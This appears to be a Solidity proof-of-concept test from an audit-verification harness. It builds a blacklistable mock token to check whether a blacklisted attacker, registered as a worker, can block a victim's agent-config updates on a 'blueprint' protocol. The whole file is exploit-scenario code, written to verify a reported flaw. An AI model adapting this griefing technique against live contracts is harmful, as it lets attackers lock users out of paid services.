// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IERC20Min_9120_L02_r3 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

contract BlacklistToken_9120_L02_r3 is IERC20Min_9120_L02_r3 {
    mapping(address => uint256) private _bal;
    mapping(address => mapping(address => uint256)) private _allow;
    mapping(address => bool) public blacklisted;
    uint256 private _supply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amt) external {
        _bal[to] += amt;
        _supply += amt;
        emit Transfer(address(0), to, amt);
    }

    function setBlacklisted(address a, bool b) external {
        blacklisted[a] = b;
    }

    function totalSupply() external view returns (uint256) { return _supply; }
    function balanceOf(address a) external view returns (uint256) { return _bal[a]; }
    function allowance(address o, address s) external view returns (uint256) { return _allow[o][s]; }

    function approve(address s, uint256 a) external returns (bool) {
        _allow[msg.sender][s] = a;
        emit Approval(msg.sender, s, a);
        return true;
    }

    function transfer(address r, uint256 a) external returns (bool) {
        require(!blacklisted[msg.sender] && !blacklisted[r], "blacklisted");
        _bal[msg.sender] -= a;
        _bal[r] += a;
        emit Transfer(msg.sender, r, a);
        return true;
    }

    function transferFrom(address f, address r, uint256 a) external returns (bool) {
        require(!blacklisted[f] && !blacklisted[r], "blacklisted");
        require(_allow[f][msg.sender] >= a, "allowance");
        _allow[f][msg.sender] -= a;
        _bal[f] -= a;
        _bal[r] += a;
        emit Transfer(f, r, a);
        return true;
    }
}

contract Exploit_9120_L02_r3 is ExhibitHarness {
    BlacklistToken_9120_L02_r3 internal token;
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant WORKER2 = address(0x1234);

    bytes4 private constant UPDATE_SEL =
        bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)"));

    function _createAgentRequest(address user, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(token));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        token = new BlacklistToken_9120_L02_r3();
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(token));

        // Configure payment token and update cost
        blueprint.addPaymentAddress(address(token));
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        // Fund victim and approve protocol
        token.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        token.approve(address(blueprint), type(uint256).max);

        // Victim creates two agent requests (status Issued, deploymentOwners set)
        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");
        bytes32 req1 = _createAgentRequest(VICTIM, pid1);
        bytes32 req2 = _createAgentRequest(VICTIM, pid2);

        // Normal worker picks up request2
        vm.prank(WORKER2);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe before: update on request2 succeeds
        vm.startPrank(VICTIM);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(UPDATE_SEL, address(token), pid2, req2, "cfg2")
        );
        vm.stopPrank();

        // Attacker is blacklisted on the token, registers as worker and picks up request1
        token.setBlacklisted(ATTACKER, true);
        vm.startPrank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"1234");
        blueprint.submitDeploymentRequest(pid1, req1);
        vm.stopPrank();

        // Probe after: update on request1 should revert if the claim were true
        vm.startPrank(VICTIM);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(UPDATE_SEL, address(token), pid1, req1, "cfg1")
        );
        vm.stopPrank();

        assertTrue(okBefore, "before probe failed");
        assertFalse(okAfter, "after probe succeeded - no DoS");
    }
}
